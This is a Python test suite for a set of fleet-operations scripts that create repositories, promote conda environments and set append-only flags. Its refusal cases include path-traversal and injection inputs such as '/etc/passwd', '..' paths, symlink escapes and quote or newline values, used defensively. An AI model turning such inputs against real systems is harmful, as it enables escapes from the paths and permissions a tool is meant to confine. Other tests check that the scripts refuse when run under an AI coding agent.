        self.assertEqual(result.returncode, 2, result.stdout + result.stderr)
        self.assertIn("fleet-apply: refused:", result.stderr)
        line = self.log_lines()[-1]
        self.assertEqual((line[1], json.loads(line[2])), ("fleet-apply", ["kit", "--no-such-option"]))
        self.assertTrue(line[4].startswith("refused:"), line)
        self.assertNotIn("not in the registry", result.stderr)  # it never reached the repo flow

    def test_kit_dispatch_hands_fleetkit_the_rest_and_the_config(self):
        fa = load("fleet-apply")
        self.use_config()
        seen = []
        stub = types.ModuleType("fleetkit")
        stub.body = lambda argv, ctx, config: seen.append((argv, ctx, config))
        real = sys.modules.get("fleetkit")
        sys.modules["fleetkit"] = stub
        self.addCleanup(lambda: sys.modules.pop("fleetkit") if real is None else sys.modules.__setitem__("fleetkit", real))
        ctx = fleetlib.Context()
        fa.body(["kit", "v9", "--dry-run"], ctx)
        self.assertEqual(len(seen), 1)
        self.assertEqual(seen[0][0], ["v9", "--dry-run"])
        self.assertIs(seen[0][1], ctx)
        self.assertEqual(seen[0][2].root, self.root)


# ---------------------------------------------------------------------------------------------- fleet-repo-new

class TestRepoNew(Sandbox):
    def snapshot(self):
        data = os.path.join(self.root, "data")  # the run log lives there; everything else must be unchanged
        return sorted(p for p in (os.path.join(d, n) for d, ds, fs in os.walk(self.root) for n in ds + fs)
                      if p != data and not p.startswith(data + os.sep))

    def refused(self, *args):
        before = self.snapshot()
        result = self.run_script("fleet-repo-new", *args)
        self.assertEqual(result.returncode, 2, result.stdout + result.stderr)
        self.assertEqual(self.snapshot(), before, "a refusal must create nothing")
        self.assertTrue(self.last_status().startswith("refused:"))
        return result

    def test_success_makes_repo_with_empty_first_commit(self):
        result = self.run_script("fleet-repo-new", "x", "alpha", "beta_2")
        self.assertEqual(result.returncode, 0, result.stderr)
        for name in ("alpha", "beta_2"):
            repo = os.path.join(self.root, "daemons", name)
            self.assertEqual(self.git(repo, "symbolic-ref", "--short", "HEAD"), "main")
            self.assertEqual(self.git(repo, "log", "--format=%s"), "%s: empty first commit" % name)
            self.assertEqual(self.git(repo, "rev-list", "--count", "HEAD"), "1")
            self.assertEqual(self.git(repo, "status", "--porcelain"), "")
        self.assertEqual(self.last_status(), "ok")

    def test_review_focus_5_bad_name_creates_nothing_even_for_the_good_names(self):
        for bad in ("Upper", "has space", "trail-", "the vault", "t2", "vault", "1lead", "", "a/b", "..", ".hidden", "x" * 65, "ünï"):
            self.refused("y", "good_one", bad, "good_two")

    def test_review_focus_5_existing_directory_creates_nothing(self):
        os.makedirs(os.path.join(self.root, "daemons", "taken"))
        self.refused("x", "fresh", "taken")
        self.assertFalse(os.path.exists(os.path.join(self.root, "daemons", "fresh")))

    def test_the_name_of_another_space_or_of_an_agent_is_refused(self):
        self.assertEqual(self.run_script("fleet-repo-new", "y", "elsewhere").returncode, 0)
        self.refused("x", "elsewhere")
        self.refused("x", "else-where", "else_where")     # one name to a reader
        self.refused("x", "z")

    def test_duplicate_and_unknown_trade_and_missing_args(self):
        self.refused("x", "same", "same")
        self.refused("notatrade", "name_a")
        self.refused("data", "name_a")
        self.refused("x")

    def test_a_broken_git_removes_only_the_directory_it_just_made(self):
        result = self.run_script("fleet-repo-new", "x", "alpha", env_extra={"PATH": "/nonexistent"})
        self.assertNotEqual(result.returncode, 0)
        self.assertFalse(os.path.exists(os.path.join(self.root, "daemons", "alpha")))

    def test_it_writes_the_entry_and_the_file_says_what_it_said_before(self):
        with open(self.toml, encoding="utf-8") as h:
            before = h.read()
        self.assertEqual(self.run_script("fleet-repo-new", "x", "alpha", "--test", "make check").returncode, 0)
        with open(self.toml, encoding="utf-8") as h:
            self.assertTrue(h.read().startswith(before.rstrip("\n")))
        alpha = factory_config.load(self.toml).spaces["alpha"]
        self.assertEqual((alpha["room"], alpha["dir"], alpha["test"], alpha["branch"]),
                         ("x", os.path.join(os.path.realpath(self.root), "daemons", "alpha"), "make check", "main"))

    def test_a_space_deeper_in_the_room(self):
        self.assertEqual(self.run_script("fleet-repo-new", "x", "alpha", "--dir", "group/inner").returncode, 0)
        self.assertEqual(factory_config.load(self.toml).spaces["alpha"]["dir"],
                         os.path.join(os.path.realpath(self.root), "daemons", "group", "inner", "alpha"))
        self.refused("x", "beta", "--dir", "../jobs")
        self.refused("x", "beta", "--dir", "group/inner/alpha")        # inside a repository
        self.refused("x", "beta", "--dir", "front end")                # a path the merge trigger cannot carry

    def test_a_room_that_is_a_repository_with_no_space_in_it_is_asked_about(self):
        subprocess.run(["git", "init", "-q", os.path.join(self.root, "daemons")], check=True)
        result = self.run_script("fleet-repo-new", "x", "alpha")
        self.assertEqual((result.returncode, "[spaces." in result.stderr, "--room-in-git" in result.stderr), (2, True, True), result.stderr)
        self.assertFalse(os.path.exists(os.path.join(self.root, "daemons", "alpha")))
        self.assertEqual(self.run_script("fleet-repo-new", "x", "alpha", "--room-in-git").returncode, 0)
        self.assertEqual(self.run_script("fleet-repo-new", "x", "beta").returncode, 0)       # it holds one now

    def test_none_is_made_inside_a_worktree(self):
        group = os.path.join(self.root, "daemons", "group")
        os.makedirs(group)
        with open(os.path.join(group, ".git"), "w") as h:
            h.write("gitdir: ../main/.git/worktrees/group\n")
        result = self.refused("x", "alpha", "--dir", "group")
        self.assertIn("another cannot be made inside it", result.stderr)

    def test_a_file_that_would_not_load_is_refused_and_nothing_is_made(self):
        with open(self.toml, "a", encoding="utf-8") as h:
            h.write('\n[spaces.al_pha]\nroom = "y"\n')
        self.refused("x", "al-pha")
        self.assertFalse(os.path.exists(os.path.join(self.root, "daemons", "al-pha")))


# ---------------------------------------------------------------------------------------------- fleet-env-promote

class TestEnvPromote(Sandbox):
    def setUp(self):
        super().setUp()
        self.envs = os.path.join(self.conda_base, "envs")
        self.live = os.path.join(self.envs, "toy_x")
        os.makedirs(os.path.join(self.live, "bin"))
        shutil.copy(self.env["FAKE_ENV_PYTHON_SRC"], os.path.join(self.live, "bin", "python"))
        os.chmod(os.path.join(self.live, "bin", "python"), 0o755)
        write(os.path.join(self.live, "marker"), "old")
        write(os.path.join(self.root, "_tools", "env-rebuild", "rebuild_envs.py"), FAKE_REBUILD, 0o755)
        self.procs = []
        self.addCleanup(self.stop_procs)

    def stop_procs(self):
        for proc in self.procs:
            proc.kill()
            proc.wait()

    def start_from(self, env_dir):
        runner = os.path.join(env_dir, "bin", "runner")
        shutil.copy("/usr/bin/sleep", runner)
        proc = subprocess.Popen([runner, "60"])
        self.procs.append(proc)
        return proc

    def marker(self, name):
        return open(os.path.join(self.envs, name, "marker")).read()

    def test_success_keeps_old_as_prev_and_rollback_restores_it(self):
        result = self.run_script("fleet-env-promote", "toy_x")
        self.assertEqual(result.returncode, 0, result.stderr + result.stdout)
        self.assertEqual(self.marker("toy_x"), "rebuilt")
        self.assertEqual(self.marker("toy_x__prev"), "old")
        self.assertFalse(os.path.exists(os.path.join(self.envs, "toy_x__rebuild")))
        self.assertIn("build --only toy_x --keep", self.calls_text())
        self.assertEqual(self.last_status(), "ok")
        back = self.run_script("fleet-env-promote", "toy_x", "--rollback")
        self.assertEqual(back.returncode, 0, back.stderr)
        self.assertEqual(self.marker("toy_x"), "old")
        self.assertEqual(self.marker("toy_x__rolledback"), "rebuilt")
        self.assertFalse(os.path.exists(os.path.join(self.envs, "toy_x__prev")))

    def test_review_focus_4_running_process_is_refused_and_named(self):
        proc = self.start_from(self.live)
        result = self.run_script("fleet-env-promote", "toy_x")
        self.assertEqual(result.returncode, 2, result.stdout + result.stderr)
        self.assertIn("PID %d" % proc.pid, result.stderr)
        self.assertEqual(self.marker("toy_x"), "old")
        self.assertNotIn("rebuild", self.calls_text(), "refused before the rehearsal")
        self.assertIn("PID %d" % proc.pid, self.last_status())
        self.assertTrue(self.last_status().startswith("refused:"))

    def test_rollback_also_refuses_while_a_process_runs(self):
        os.makedirs(os.path.join(self.envs, "toy_x__prev", "bin"))
        proc = self.start_from(self.live)
        result = self.run_script("fleet-env-promote", "toy_x", "--rollback")
        self.assertEqual(result.returncode, 2)
        self.assertIn("PID %d" % proc.pid, result.stderr)
        self.assertEqual(self.marker("toy_x"), "old")

    def test_a_process_in_the_prev_or_another_env_does_not_block(self):
        other = os.path.join(self.envs, "toy_y")
        os.makedirs(os.path.join(other, "bin"))
        self.start_from(other)
        self.assertEqual(self.run_script("fleet-env-promote", "toy_x").returncode, 0)

    def test_rehearsal_not_green_is_refused_and_the_live_env_is_untouched(self):
        write(self.env["FAKE_REBUILD_RC"], "1")
        result = self.run_script("fleet-env-promote", "toy_x")
        self.assertEqual(result.returncode, 2, result.stderr)
        self.assertIn("not green", result.stderr)
        self.assertEqual(self.marker("toy_x"), "old")
        self.assertNotIn("rename", self.calls_text())

    def test_rebuilt_env_must_be_python_3_10(self):
        write(self.env["FAKE_REBUILT_VERSION"], "Python 3.12.3\n")
        result = self.run_script("fleet-env-promote", "toy_x")
        self.assertEqual(result.returncode, 2)
        self.assertIn("not Python 3.10", result.stderr)
        self.assertEqual(self.marker("toy_x"), "old")

    def test_editable_installs_the_rebuilt_env_lacks_are_refused_unless_allowed(self):
        write(os.path.join(self.live, "editables.json"), json.dumps([{"name": "widget_feed"}]))
        result = self.run_script("fleet-env-promote", "toy_x")
        self.assertEqual(result.returncode, 2)
        self.assertIn("widget-feed", result.stderr)
        self.assertEqual(self.marker("toy_x"), "old")
        self.assertEqual(self.run_script("fleet-env-promote", "toy_x", "--allow-missing-editables").returncode, 0)

    def test_bad_names_and_missing_prev(self):
        for name in ("widget_feed", "toy_x__prev", "TOY_x", "toy_", "toy_keeper"):
            self.assertEqual(self.run_script("fleet-env-promote", name).returncode, 2, name)
        self.assertEqual(self.run_script("fleet-env-promote", "toy_x", "--rollback").returncode, 2)  # no __prev
        self.assertEqual(self.run_script("fleet-env-promote", "toy_nolive").returncode, 2)

    def test_a_second_promote_replaces_the_older_prev(self):
        self.assertEqual(self.run_script("fleet-env-promote", "toy_x").returncode, 0)
        self.assertEqual(self.run_script("fleet-env-promote", "toy_x").returncode, 0)
        self.assertEqual(self.marker("toy_x__prev"), "rebuilt")

    def test_env_names_and_python_come_from_the_config(self):
        self.config["naming"] = {"env_prefix": "shop_", "python": "3.12"}
        self.config["agents.y"]["env"] = "-"
        self.config["agents.z"]["env"] = "toy_x"     # an agent may name its env outright
        self.save_config()
        refused = self.run_script("fleet-env-promote", "shop_y")
        self.assertEqual(refused.returncode, 2)
        self.assertIn("shop_<stem>", refused.stderr)
        write(self.env["FAKE_REBUILT_VERSION"], "Python 3.12.3\n")
        result = self.run_script("fleet-env-promote", "toy_x")
        self.assertEqual(result.returncode, 0, result.stderr + result.stdout)
        write(self.env["FAKE_REBUILT_VERSION"], "Python 3.10.14\n")
        again = self.run_script("fleet-env-promote", "toy_x")
        self.assertEqual(again.returncode, 2)
        self.assertIn("not Python 3.12", again.stderr)

    def test_no_rebuild_script_in_the_config_is_refused_before_anything_runs(self):
        del self.config["ops"]["rebuild_script"]
        self.save_config()
        result = self.run_script("fleet-env-promote", "toy_x")
        self.assertEqual(result.returncode, 2)
        self.assertIn("ops.rebuild_script", result.stderr)
        self.assertNotIn("rebuild", self.calls_text())
        self.assertEqual(self.marker("toy_x"), "old")


# ---------------------------------------------------------------------------------------------- fleet-seal

class TestSeal(Sandbox):
    def setUp(self):
        super().setUp()
        self.data = os.path.join(self.root, "data", "primary")
        rendered = fleetlib.render_seal(slurp(os.path.join(WORK, "fleet-seal")), self.data,
                                        os.path.join(self.data, "fleet-ops", "fleet-ops.log"))
        write(os.path.join(self.tmp, "sealcopy", "fleet-seal"), rendered)
        self.fs = load("fleet-seal", os.path.join(self.tmp, "sealcopy", "fleet-seal"))
        os.makedirs(os.path.join(self.data, "graph"))
        write(os.path.join(self.data, "graph", "chain.log"), "x")
        write(os.path.join(self.tmp, "outside.txt"), "x")
        self.sealed = []
        import pwd
        self.user = pwd.getpwuid(os.getuid()).pw_name

    def stub_setter(self, fd):
        self.sealed.append(os.fstat(fd).st_ino)

    def main(self, *args, environ=None, module=None):
        env = {"SUDO_USER": self.user}
        env.update(environ or {})
        return (module or self.fs).main(list(args), environ=env, geteuid=lambda: 0,
                                        setter=self.stub_setter, lister=lambda path: "----a--------- " + path)

    def refused(self, path, fragment=None):
        code = self.main(path)
        self.assertEqual(code, 2, path)
        self.assertEqual(self.sealed, [], "nothing may be changed on a refusal: " + path)
        self.assertTrue(open(os.path.join(self.data, "fleet-ops", "fleet-ops.log")).read().splitlines()[-1].split("\t")[4].startswith("refused:"))

    def test_review_focus_1_symlink_is_refused(self):
        os.symlink(os.path.join(self.data, "graph", "chain.log"), os.path.join(self.data, "link.log"))
        self.refused(os.path.join(self.data, "link.log"))
        os.symlink(os.path.join(self.tmp, "outside.txt"), os.path.join(self.data, "out.log"))
        self.refused(os.path.join(self.data, "out.log"))

    def test_review_focus_1_a_symlinked_parent_is_refused(self):
        os.symlink(os.path.join(self.data, "graph"), os.path.join(self.data, "g2"))
        self.refused(os.path.join(self.data, "g2", "chain.log"))
        os.symlink(self.tmp, os.path.join(self.data, "up"))
        self.refused(os.path.join(self.data, "up", "outside.txt"))

    def test_review_focus_1_dotdot_is_refused(self):
        self.refused(os.path.join(self.data, "graph", "..", "graph", "chain.log"))
        self.refused(os.path.join(self.data, "..", "primary", "graph"))
        self.refused(os.path.join(self.data, os.pardir, os.pardir, os.pardir, "outside.txt"))

    def test_review_focus_1_outside_the_seal_root_is_refused(self):
        self.refused(os.path.join(self.tmp, "outside.txt"))
        self.refused("/etc/passwd")
        self.refused(self.data + "_sibling/x")
        self.refused(os.path.join(os.path.dirname(self.data), "other.txt"))
        self.refused(self.data)                                    # the seal root itself
        self.refused(os.path.join(self.data, "missing.log"))      # does not exist
        self.refused("")

    def test_options_and_extra_arguments_are_refused(self):
        for args in (["-a", "x"], ["--remove", os.path.join(self.data, "graph")], [], ["a", "b"]):
            self.assertEqual(self.main(*args), 2, args)
        self.assertEqual(self.sealed, [])

    def test_a_real_file_and_a_directory_are_sealed_and_listed(self):
        for target in (os.path.join(self.data, "graph", "chain.log"), os.path.join(self.data, "graph")):
            self.assertEqual(self.main(target), 0)
        self.assertEqual(self.sealed, [os.stat(os.path.join(self.data, "graph", "chain.log")).st_ino, os.stat(os.path.join(self.data, "graph")).st_ino])
        lines = open(os.path.join(self.data, "fleet-ops", "fleet-ops.log")).read().splitlines()
        self.assertEqual([l.split("\t")[4] for l in lines], ["ok", "ok"])

    def test_refuses_unless_root_and_without_sudo_user(self):
        env = {"SUDO_USER": self.user}
        self.assertEqual(self.fs.main([self.data + "/graph"], environ=env, geteuid=lambda: 1000, setter=self.stub_setter), 2)
        self.assertEqual(self.fs.main([self.data + "/graph"], environ={}, geteuid=lambda: 0, setter=self.stub_setter), 2)
        self.assertEqual(self.sealed, [])

    def test_claudecode_set_is_refused_and_logged(self):
        self.assertEqual(self.main(os.path.join(self.data, "graph", "chain.log"), environ={"CLAUDECODE": "1"}), 2)
        self.assertEqual(self.sealed, [])
        self.assertIn("CLAUDECODE", open(os.path.join(self.data, "fleet-ops", "fleet-ops.log")).read())

    def test_the_unrendered_template_refuses_every_call_and_writes_nothing(self):
        template = load("fleet-seal")
        self.assertEqual((template.SEAL_ROOT, template.LOG_PATH), ("@SEAL_ROOT@", "@LOG_PATH@"))
        self.assertEqual(self.main(os.path.join(self.data, "graph", "chain.log"), module=template), 2)
        self.assertEqual(self.sealed, [])
        self.assertFalse(os.path.exists(os.path.join(self.data, "fleet-ops")))

    def test_source_has_no_path_that_clears_the_flag(self):
        source = open(os.path.join(WORK, "fleet-seal")).read()
        code = re.sub(r'""".*?"""', "", source, flags=re.S)
        code = "\n".join(line.split("#")[0] for line in code.splitlines())
        self.assertNotRegex(code, r"chattr")                       # no external chattr is called at all
        self.assertNotRegex(code, r"""['"][-+]a['"]""")
        self.assertNotRegex(code, r"&\s*~|\^\s*FS_APPEND|&=\s*~")  # no bit is ever cleared
        self.assertEqual(len(re.findall(r"FS_IOC_SETFLAGS", code)), 2)     # its definition and its one use
        self.assertRegex(code, r"buffer\[0\] = buffer\[0\] \| FS_APPEND_FL")
        self.assertEqual(self.fs.FS_APPEND_FL, 0x20)
        self.assertTrue(source.startswith("#!/usr/bin/python3 -I\n"))
        for name in ("fleetlib", "factory_config", "tomllib", "factory.toml"):
            self.assertNotIn(name, code)                           # root code imports and reads nothing of the kit's

    def test_getflags_constant_against_a_real_file(self):
        """Read-only: FS_IOC_GETFLAGS is what chattr's lsattr uses; the constant must work on a real filesystem."""
        import array, fcntl
        path = os.path.join(self.tmp, "probe")
        write(path, "x")
        fd = os.open(path, os.O_RDONLY)
        try:
            buf = array.array("i", [0])
            try:
                fcntl.ioctl(fd, self.fs.FS_IOC_GETFLAGS, buf, True)
            except OSError as error:
                if error.errno in (errno.ENOTTY, errno.EOPNOTSUPP, errno.ENOSYS):
                    self.skipTest("this temp filesystem has no attribute flags")
                raise
            self.assertEqual(buf[0] & self.fs.FS_APPEND_FL, 0)
        finally:
            os.close(fd)

    def test_log_line_has_the_same_shape_as_the_other_scripts(self):
        mine = self.fs.log_line(["/x"], "refused: why").rstrip("\n").split("\t")
        theirs = fleetlib.log_line("fleet-seal", ["/x"], None, "refused: why").rstrip("\n").split("\t")
        self.assertEqual(len(mine), 5)
        self.assertEqual(mine[1:], theirs[1:])


class TestRenderSeal(unittest.TestCase):
    def setUp(self):
        self.template = slurp(os.path.join(WORK, "fleet-seal"))

    def test_fills_in_both_paths_and_nothing_else(self):
        text = fleetlib.render_seal(self.template, "/srv/data/primary", "/srv/data/primary/ops/run.log")
        self.assertIn('SEAL_ROOT = "/srv/data/primary"\n', text)
        self.assertIn('LOG_PATH = "/srv/data/primary/ops/run.log"\n', text)
        self.assertNotIn("@SEAL_ROOT@", text)
        self.assertNotIn("@LOG_PATH@", text)
        self.assertEqual(len(text.splitlines()), len(self.template.splitlines()))
        compile(text, "fleet-seal", "exec")

    def test_refuses_paths_it_cannot_put_safely_into_the_source(self):
        cases = [("srv/data", "/srv/data/log"), ("/srv/data", "log/x"), ('/srv/da"ta', '/srv/da"ta/log'),
                 ("/srv/data", "/srv/data/l'og"), ("/srv/da\nta", "/srv/da\nta/log"), ("/srv/data", "/srv/data/a\\b"),
                 ("/srv/data/", "/srv/data/log"), ("/srv/./data", "/srv/data/log"), ("/srv/data", "/srv/other/log"),
                 ("/srv/data", "/srv/data"), ("/srv/data", "/srv/database/log"), ("/srv/@x", "/srv/@x/log"), ("", "/x/log")]
        for root, log in cases:
            with self.assertRaises(fleetlib.Refused, msg=(root, log)):
                fleetlib.render_seal(self.template, root, log)

    def test_refuses_a_template_without_exactly_one_of_each_placeholder(self):
        with self.assertRaises(fleetlib.Refused):
            fleetlib.render_seal(self.template.replace('LOG_PATH = "@LOG_PATH@"', ""), "/srv/d", "/srv/d/log")
        with self.assertRaises(fleetlib.Refused):
            fleetlib.render_seal(self.template + '\nSEAL_ROOT = "@SEAL_ROOT@"\n', "/srv/d", "/srv/d/log")


# ---------------------------------------------------------------------------------------------- shared rules

SCRIPTS = {
    "fleet-apply": ["jobs/pipe_a"],
    "fleet-repo-new": ["x", "zzz"],
    "fleet-env-promote": ["toy_x"],
    "fleet-seal": ["/nonexistent"],
}


class TestClaudeCode(Sandbox):
    def test_every_script_refuses_with_claudecode_set_and_changes_nothing(self):
        write(self.crontab, "# untouched\n")
        os.makedirs(os.path.join(self.conda_base, "envs", "toy_x", "bin"))
        for name, args in SCRIPTS.items():
            before = (open(self.crontab).read(), sorted(os.listdir(os.path.join(self.root, "daemons"))),
                      sorted(os.listdir(os.path.join(self.conda_base, "envs"))))
            result = self.run_script(name, *args, env_extra={"CLAUDECODE": "1"})
            self.assertEqual(result.returncode, 2, (name, result.stderr))
            self.assertIn("CLAUDECODE", result.stderr)
            after = (open(self.crontab).read(), sorted(os.listdir(os.path.join(self.root, "daemons"))),
                     sorted(os.listdir(os.path.join(self.conda_base, "envs"))))
            self.assertEqual(before, after, name)
            self.assertEqual(self.calls_text(), "", name)
        refused = [line for line in self.log_lines() if line[4].startswith("refused: CLAUDECODE")]
        self.assertEqual([line[1] for line in refused], ["fleet-apply", "fleet-repo-new", "fleet-env-promote"])  # seal has no user to log under


class TestConfig(Sandbox):
    def assert_nothing_done(self, result):
        self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
        self.assertIn("settings cannot be read", result.stderr)
        self.assertIn("nothing was done", result.stderr)
        self.assertFalse(os.path.exists(self.log))
        self.assertFalse(os.path.exists(os.path.join(self.root, "daemons", "zzz")))
        self.assertEqual(self.calls_text(), "")

    def test_a_missing_factory_toml_stops_every_command_with_exit_1(self):
        for name, args in SCRIPTS.items():
            if name != "fleet-seal":
                self.assert_nothing_done(self.run_script(name, *args, env_extra={"FACTORY_TOML": os.path.join(self.tmp, "nope.toml")}))

    def test_a_broken_or_incomplete_factory_toml_stops_with_exit_1(self):
        write(self.toml, "[project\nname = ")
        self.assert_nothing_done(self.run_script("fleet-repo-new", "x", "zzz"))
        write(self.toml, '[project]\nname = "Toyshop"\nroot = "%s"\n[owner]\nname = "Owner"\n[layout]\nvault = "v"\ncorrespondence = "correspondence"\n[agents.a]\ntype = "vault"\n[agents.b]\ntype = "vault"\n' % self.root)
        self.assert_nothing_done(self.run_script("fleet-repo-new", "x", "zzz"))  # two vaults

    def test_the_run_log_path_comes_from_the_config(self):
        self.config["ops"]["run_log"] = "logs/ops/runs.tsv"
        self.save_config()
        self.assertEqual(self.run_script("fleet-repo-new", "x", "zzz").returncode, 0)
        lines = self.log_lines(os.path.join(self.root, "logs", "ops", "runs.tsv"))
        self.assertEqual([(l[1], l[4]) for l in lines], [("fleet-repo-new", "ok")])
        self.assertFalse(os.path.exists(self.log))

    def test_fleetlib_reads_every_value_from_the_config(self):
        self.config["ops"].update(system_python="/opt/py/bin/python3", conda_envs_dir="~/envs", registry="/abs/reg.json")
        self.save_config()
        self.use_config()
        self.assertEqual(fleetlib.root(), self.root)
        self.assertEqual(fleetlib.log_path(), os.path.join(self.root, "data", "primary", "fleet-ops", "fleet-ops.log"))
        self.assertEqual(fleetlib.registry_path(), "/abs/reg.json")
        self.assertEqual(fleetlib.system_python(), "/opt/py/bin/python3")
        self.assertEqual(fleetlib.envs_dir(self.home), os.path.join(self.home, "envs"))
        self.assertTrue(fleetlib.stem_pattern().fullmatch("a_b2"))
        self.assertFalse(fleetlib.stem_pattern().fullmatch("A"))


class TestRunLog(Sandbox):
    LINE = re.compile(r"^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ$")

    def test_every_refusal_and_every_success_writes_one_line(self):
        self.save_registry()
        self.assertEqual(self.run_script("fleet-repo-new", "x", "ok_one").returncode, 0)
        self.assertEqual(self.run_script("fleet-repo-new", "x", "Bad").returncode, 2)
        self.assertEqual(self.run_script("fleet-apply", "nope").returncode, 2)
        self.assertEqual(self.run_script("fleet-env-promote", "bad").returncode, 2)
        self.assertEqual(self.run_script("fleet-repo-new", "x", "x", env_extra={"CLAUDECODE": "1"}).returncode, 2)
        lines = self.log_lines()
        self.assertEqual([line[1] for line in lines], ["fleet-repo-new", "fleet-repo-new", "fleet-apply", "fleet-env-promote", "fleet-repo-new"])
        self.assertEqual(lines[0][4], "ok")
        for line in lines[1:]:
            self.assertTrue(line[4].startswith("refused: "), line)
        for line in lines:
            self.assertEqual(len(line), 5)
            self.assertRegex(line[0], self.LINE)
            self.assertIsInstance(json.loads(line[2]), list)
        self.assertEqual(json.loads(lines[0][2]), ["x", "ok_one"])
        self.assertEqual(lines[0][3], "-")
        self.assertNotIn("\r", open(self.log).read())

    def test_usage_error_is_a_logged_refusal_and_help_logs_nothing(self):
        self.save_registry()
        self.assertEqual(self.run_script("fleet-apply").returncode, 2)
        self.assertTrue(self.last_status().startswith("refused: usage"))
        count = len(self.log_lines())
        self.assertEqual(self.run_script("fleet-apply", "--help").returncode, 0)
        self.assertEqual(len(self.log_lines()), count)

    def test_an_unwritable_log_stops_the_work(self):
        self.save_registry()
        os.makedirs(os.path.dirname(self.log))
        os.makedirs(self.log)  # the log path is a directory: it cannot be appended to
        result = self.run_script("fleet-repo-new", "x", "never")
        self.assertEqual(result.returncode, 1)
        self.assertFalse(os.path.exists(os.path.join(self.root, "daemons", "never")))


# ---------------------------------------------------------------------------------------------- registry and files

EXAMPLE_REGISTRY = os.path.join(KIT, "docs", "examples", "fleet-registry.json")
OWN_FILES = [os.path.join(WORK, name) for name in list(SCRIPTS) + ["fleetlib.py"]] + [
    EXAMPLE_REGISTRY, os.path.join(KIT, "docs", "fleet-ops.md")]


class TestShippedFiles(unittest.TestCase):
    def test_example_registry_shape(self):
        registry = json.load(slurp_file(EXAMPLE_REGISTRY))
        self.assertEqual(registry["format"], 1)
        self.assertRegex(registry["crontab_installer"]["sha256"], r"^[0-9a-f]{64}$")
        self.assertNotIn("trades", registry)  # the repositories are [spaces.<name>] in factory.toml
        for key, entry in registry["repos"].items():
            self.assertFalse(key.startswith("/"), key)
            for step in entry.get("steps", [entry]):
                self.assertTrue(step["kind"] == "crontab" or step["kind"].startswith("unit:"), key)
        self.assertNotIn("/home/", slurp(EXAMPLE_REGISTRY))

    def test_no_absolute_home_path_or_crlf_in_any_shipped_file(self):
        for path in OWN_FILES:
            data = slurp(path, "rb")
            self.assertNotIn(b"\r", data, path)
            self.assertNotIn(b"/home/", data, path)

    def test_scripts_are_executable_and_use_the_system_python(self):
        for name in SCRIPTS:
            path = os.path.join(WORK, name)
            self.assertTrue(os.stat(path).st_mode & stat.S_IXUSR, name)
            self.assertTrue(slurp(path).splitlines()[0].startswith("#!/usr/bin/python3"), name)


if __name__ == "__main__":
    unittest.main(verbosity=1, warnings="ignore")
